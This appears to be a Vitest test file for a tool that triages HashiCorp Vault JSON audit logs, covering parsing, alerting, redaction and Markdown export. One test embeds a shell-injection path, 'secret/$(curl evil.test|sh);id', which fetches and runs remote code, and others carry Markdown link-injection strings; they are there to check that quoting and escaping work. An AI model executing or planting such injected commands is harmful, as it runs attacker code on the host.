import { describe, expect, it } from 'vitest'
import { analyzeAuditLog, buildSampleAuditLog, isVaultAuditEntry, mergeMatchResults } from '../src/auditAnalyzer.js'
import { analyze } from '../src/matcher.js'
import { analyzeTimeline } from '../src/timeline.js'
import { buildTicketMarkdown } from '../src/exportMarkdown.js'

describe('analyzeAuditLog', () => {
  it('returns null for non-audit inputs including Vault server JSON logs', () => {
    expect(analyzeAuditLog('')).toBeNull()
    expect(analyzeAuditLog('2026-12-06T10:00:00Z [ERROR] core: Vault is sealed')).toBeNull()
    expect(
      analyzeAuditLog(
        JSON.stringify({ '@level': 'error', '@message': 'core: failed to unseal', '@module': 'core' }),
      ),
    ).toBeNull()
    expect(isVaultAuditEntry({ type: 'other', request: { path: 'secret/foo' } })).toBe(false)
    expect(isVaultAuditEntry({ type: 'response', request: { path: 'secret/foo' } })).toBe(true)
  })

  it('parses clean Vault audit logs with zero errors', () => {
    const log = [
      JSON.stringify({
        time: '2026-12-06T10:00:00Z',
        type: 'request',
        auth: { display_name: 'approle-app' },
        request: { id: 'req-1', operation: 'read', path: 'secret/data/app', remote_address: '10.0.0.5' },
      }),
      JSON.stringify({
        time: '2026-12-06T10:00:00.012Z',
        type: 'response',
        auth: { display_name: 'approle-app' },
        request: { id: 'req-1', operation: 'read', path: 'secret/data/app', remote_address: '10.0.0.5' },
        response: { mount_type: 'kv' },
      }),
    ].join('\n')

    const report = analyzeAuditLog(log)
    expect(report).not.toBeNull()
    expect(report.auditLines).toBe(2)
    expect(report.totalRequests).toBe(1)
    expect(report.errorCount).toBe(0)
    expect(report.errorGroups).toHaveLength(0)

    const { markdown } = buildTicketMarkdown({ rawInput: log, results: [], audit: report })
    expect(markdown).toContain('### Vault JSON Audit Log Error Triage')
    expect(markdown).toContain('with 0 errors')
    expect(markdown).not.toContain('No exact error pattern matched')
  })

  it('deduplicates paired request/response entries by request.id and merges metadata', () => {
    const log = [
      JSON.stringify({
        time: '2026-12-06T10:00:00Z',
        type: 'request',
        auth: { display_name: 'ldap-alice' },
        request: { id: 'req-dup', operation: 'read', path: 'secret/data/prod', remote_address: '10.1.2.3' },
        error: 'permission denied',
      }),
      JSON.stringify({
        time: '2026-12-06T10:00:00.005Z',
        type: 'response',
        request: { id: 'req-dup', operation: 'read', path: 'secret/data/prod' },
        error: '1 error occurred:\n\t* permission denied\n\n',
      }),
    ].join('\n')

    const report = analyzeAuditLog(log)
    expect(report.totalRequests).toBe(1)
    expect(report.errorCount).toBe(1)
    expect(report.errorGroups).toHaveLength(1)
    expect(report.errorGroups[0].error).toBe('permission denied')
    expect(report.errorGroups[0].topIps[0].key).toBe('10.1.2.3')
    expect(report.errorGroups[0].topPrincipals[0].key).toBe('ldap-alice')
  })

  it('handles syslog-prefixed audit lines and ignores HMAC-hashed response.data.error', () => {
    const lines = [
      'Dec  6 10:00:01 vault-1 vault-audit: ' +
        JSON.stringify({
          time: '2026-12-06T10:00:01Z',
          type: 'response',
          request: { id: 'r1', operation: 'read', path: 'secret/data/a', remote_address: '10.0.0.10' },
          response: { data: { error: 'hmac-sha256:abcdef123456' } },
        }),
      'Dec  6 10:00:02 vault-1 vault-audit: ' +
        JSON.stringify({
          time: '2026-12-06T10:00:02Z',
          type: 'response',
          request: { id: 'r2', operation: 'read', path: 'secret/data/b', remote_address: '10.0.0.10' },
          response: { data: { error: 'Vault is sealed' } },
        }),
    ].join('\n')

    const report = analyzeAuditLog(lines)
    expect(report.auditLines).toBe(2)
    expect(report.errorCount).toBe(1)
    expect(report.errorGroups[0].path).toBe('secret/data/b')
    expect(report.errorGroups[0].error).toBe('Vault is sealed')
    expect(report.alerts.some((a) => a.category === 'sealed')).toBe(true)
  })

  it('detects 403 bursts, lockouts, quota throttling, hotspot IPs, and links playbooks on sample audit log', () => {
    const sample = buildSampleAuditLog()
    const report = analyzeAuditLog(sample)
    expect(report).not.toBeNull()
    expect(report.totalRequests).toBe(10)
    expect(report.errorCount).toBe(9)
    expect(report.topIps[0]).toEqual({ key: '10.24.8.42', count: 8 })
    expect(report.topPaths[0]).toEqual({ key: 'secret/data/prod/payments/db', count: 5 })
    expect(report.topNamespaces.some((n) => n.key === 'prod/')).toBe(true)

    const alertCategories = report.alerts.map((a) => a.category)
    expect(alertCategories).toContain('permission_denied')
    expect(alertCategories).toContain('lockout')
    expect(alertCategories).toContain('quota')
    expect(alertCategories).toContain('hotspot')

    const permGroup = report.errorGroups.find((g) => g.path === 'secret/data/prod/payments/db')
    expect(permGroup.count).toBe(5)
    expect(permGroup.peakIn5m).toBe(5)
    expect(permGroup.playbook?.id).toBe('token-permission-denied')

    const lockoutGroup = report.errorGroups.find((g) => g.category === 'lockout')
    expect(lockoutGroup.playbook?.id).toBe('auth-user-locked-out')

    // Per-group matchedResults surfaces matching playbooks independently
    const matchIds = report.matchedResults.map((m) => m.entry.id)
    expect(matchIds).toContain('token-permission-denied')
    expect(matchIds).toContain('auth-user-locked-out')
  })

  it('shell-quotes untrusted paths, classifies WAL overload separately, avoids sparse critical bursts, preserves mixed server logs, and keeps all IPs', () => {
    // 1. Shell injection prevention in vault token capabilities command
    const evilPath = 'secret/$(curl evil.test|sh);id'
    const evilLog = JSON.stringify({
      time: '2026-12-06T10:00:00Z',
      type: 'response',
      request: { id: 'r-evil', operation: 'read', path: evilPath, remote_address: '10.0.0.1' },
      error: 'permission denied',
    })
    const evilReport = analyzeAuditLog(evilLog)
    const permAlert = evilReport.alerts.find((a) => a.category === 'permission_denied')
    expect(permAlert.command).toBe(`vault token capabilities -- '${evilPath}'`)

    // 2. WAL overload classified separately from rate-limit quotas
    const walLog = JSON.stringify({
      time: '2026-12-06T10:00:00Z',
      type: 'response',
      request: { id: 'r-wal', operation: 'update', path: 'auth/token/create', remote_address: '10.0.0.2' },
      error: 'overloaded, try again later',
    })
    const walReport = analyzeAuditLog(walLog)
    expect(walReport.errorGroups[0].category).toBe('overload')
    expect(walReport.alerts.some((a) => a.category === 'overload')).toBe(true)
    expect(walReport.alerts.some((a) => a.category === 'quota')).toBe(false)

    // 3. Sparse denials across 5 separate days do not trigger a critical burst
    const sparseLog = [1, 2, 3, 4, 5]
      .map((day) =>
        JSON.stringify({
          time: `2026-12-0${day}T10:00:00Z`,
          type: 'response',
          request: { id: `r-day-${day}`, operation: 'read', path: 'secret/data/a', remote_address: '10.0.0.3' },
          error: 'permission denied',
        }),
      )
      .join('\n')
    const sparseReport = analyzeAuditLog(sparseLog)
    const sparseAlert = sparseReport.alerts.find((a) => a.category === 'permission_denied')
    expect(sparseAlert.severity).toBe('warning')
    expect(sparseAlert.title).not.toContain('burst')

    // 4. Mixed audit + server log preserves server errors
    const mixedLog = [
      JSON.stringify({
        time: '2026-12-06T10:00:00Z',
        type: 'response',
        request: { id: 'r-ok', operation: 'read', path: 'secret/data/ok', remote_address: '10.0.0.4' },
      }),
      '2026-12-06T10:00:01Z [WARN] storage.raft: heartbeat timeout reached, starting election: last-leader-addr=10.0.0.2:8201',
    ].join('\n')
    const mixedReport = analyzeAuditLog(mixedLog)
    expect(mixedReport.nonAuditText).toContain('heartbeat timeout reached')
    const merged = mergeMatchResults(analyze(mixedReport.nonAuditText, { limit: 5 }), mixedReport.matchedResults)
    expect(merged.some((m) => m.entry.id === 'raft-heartbeat-election')).toBe(true)

    // 5. Full allIps preserves 6th+ IP in an error group
    const manyIpsLog = [1, 2, 3, 4, 5, 6, 7]
      .map((n) =>
        JSON.stringify({
          time: '2026-12-06T10:00:00Z',
          type: 'response',
          request: { id: `r-ip-${n}`, operation: 'read', path: 'secret/data/shared', remote_address: `10.0.0.${n}` },
          error: 'permission denied',
        }),
      )
      .join('\n')
    const manyIpsReport = analyzeAuditLog(manyIpsLog)
    expect(manyIpsReport.errorGroups[0].topIps).toHaveLength(5)
    expect(manyIpsReport.errorGroups[0].allIps).toContain('10.0.0.7')

    // 6. Rate-limit error containing "try again later" stays quota (not WAL overload)
    const retryQuotaLog = JSON.stringify({
      time: '2026-12-06T10:00:00Z',
      type: 'response',
      request: { id: 'r-quota-retry', operation: 'read', path: 'secret/data/app', remote_address: '10.0.0.8' },
      error: 'rate limit quota exceeded, try again later',
    })
    const retryQuotaReport = analyzeAuditLog(retryQuotaLog)
    expect(retryQuotaReport.errorGroups[0].category).toBe('quota')
    expect(retryQuotaReport.alerts.some((a) => a.category === 'overload')).toBe(false)

    // 7. mergeMatchResults ranks exact Tier 2 above fuzzy Tier 1 (matching matcher.js rankBucket)
    const fuzzyTier1 = { entry: { id: 'fuzzy-t1' }, score: 0.9, regexHits: 0, matchedLines: [] }
    const exactTier2 = { entry: { id: 'exact-t2', tier: 2 }, score: 0.65, regexHits: 1, matchedLines: ['a'] }
    const exactTier1 = { entry: { id: 'exact-t1' }, score: 0.6, regexHits: 1, matchedLines: ['b'] }
    const ordered = mergeMatchResults([fuzzyTier1], [exactTier2, exactTier1]).map((r) => r.entry.id)
    expect(ordered).toEqual(['exact-t1', 'exact-t2', 'fuzzy-t1'])
  })

  it('redacts IPv4/IPv6 addresses and escapes Markdown injection in ticket export', () => {
    const log = [
      JSON.stringify({
        time: '2026-12-06T11:00:00Z',
        type: 'response',
        auth: { display_name: '[evil](https://evil.test)' },
        request: { id: 'r-v6-1', operation: 'read', path: 'secret/data/app', remote_address: '2001:db8::42' },
        error: 'permission denied [click](https://evil.test)',
      }),
      JSON.stringify({
        time: '2026-12-06T11:00:01Z',
        type: 'response',
        auth: { display_name: '[evil](https://evil.test)' },
        request: { id: 'r-v6-2', operation: 'read', path: 'secret/data/app', remote_address: '10.99.88.77' },
        error: 'permission denied [click](https://evil.test)',
      }),
    ].join('\n')

    const report = analyzeAuditLog(log)
    const { markdown, redaction } = buildTicketMarkdown({
      rawInput: log,
      results: [],
      audit: report,
      redact: true,
    })

    const triageSection = markdown.split('### Input log')[0]
    expect(triageSection).toContain('### Vault JSON Audit Log Error Triage')
    expect(markdown).not.toContain('2001:db8::42')
    expect(markdown).not.toContain('10.99.88.77')
    expect(triageSection).toContain('[REDACTED_IP]')
    expect(triageSection).not.toContain('[click](https://evil.test)')
    expect(triageSection).not.toContain('[evil](https://evil.test)')
    expect(triageSection).toContain('\\[click\\]\\(https://evil.test\\)')
    expect(redaction.total).toBeGreaterThan(0)
  })

  it('preserves original server-log line numbers and excludes audit-only matches from mixed-log timelines', () => {
    const mixed = [
      JSON.stringify({
        time: '2026-12-06T10:00:00Z',
        type: 'request',
        request: { id: 'mix-1', operation: 'read', path: 'secret/data/db', remote_address: '10.0.0.10' },
      }),
      JSON.stringify({
        time: '2026-12-06T10:00:00Z',
        type: 'response',
        request: { id: 'mix-1', operation: 'read', path: 'secret/data/db', remote_address: '10.0.0.10' },
        error: 'permission denied',
      }),
      JSON.stringify({
        time: '2026-12-06T10:00:01Z',
        type: 'request',
        request: { id: 'mix-2', operation: 'read', path: 'secret/data/db', remote_address: '10.0.0.10' },
      }),
      JSON.stringify({
        time: '2026-12-06T10:00:01Z',
        type: 'response',
        request: { id: 'mix-2', operation: 'read', path: 'secret/data/db', remote_address: '10.0.0.10' },
        error: 'permission denied',
      }),
      '2026-12-06T10:00:02Z [ERROR] core: error during forwarded RPC request: error="x509: certificate signed by unknown authority"',
      '2026-12-06T10:00:03Z [WARN]  storage.raft: heartbeat timeout reached, starting election',
    ].join('\n')

    const audit = analyzeAuditLog(mixed)
    expect(audit.totalRequests).toBe(2)
    expect(audit.errorCount).toBe(2)
    expect(audit.nonAuditLineNumbers).toEqual([5, 6])

    const serverMatches = analyze(audit.nonAuditText, { limit: Infinity })
    const timeline = analyzeTimeline(audit.nonAuditText, serverMatches, {
      lineNumbers: audit.nonAuditLineNumbers,
    })

    expect(timeline.totalLines).toBe(2)
    expect(timeline.errorLines).toBe(1)
    expect(timeline.warnLines).toBe(1)
    expect(timeline.entries.some((e) => e.id === 'token-permission-denied')).toBe(false)
    expect(timeline.entries.every((e) => e.firstLine !== null)).toBe(true)
    expect(timeline.byId['tls-unknown-authority'].firstLine).toBe(5)
    expect(timeline.byId['raft-heartbeat-election'].firstLine).toBe(6)
    expect(timeline.firstErrorId).toBe('tls-unknown-authority')
  })
})
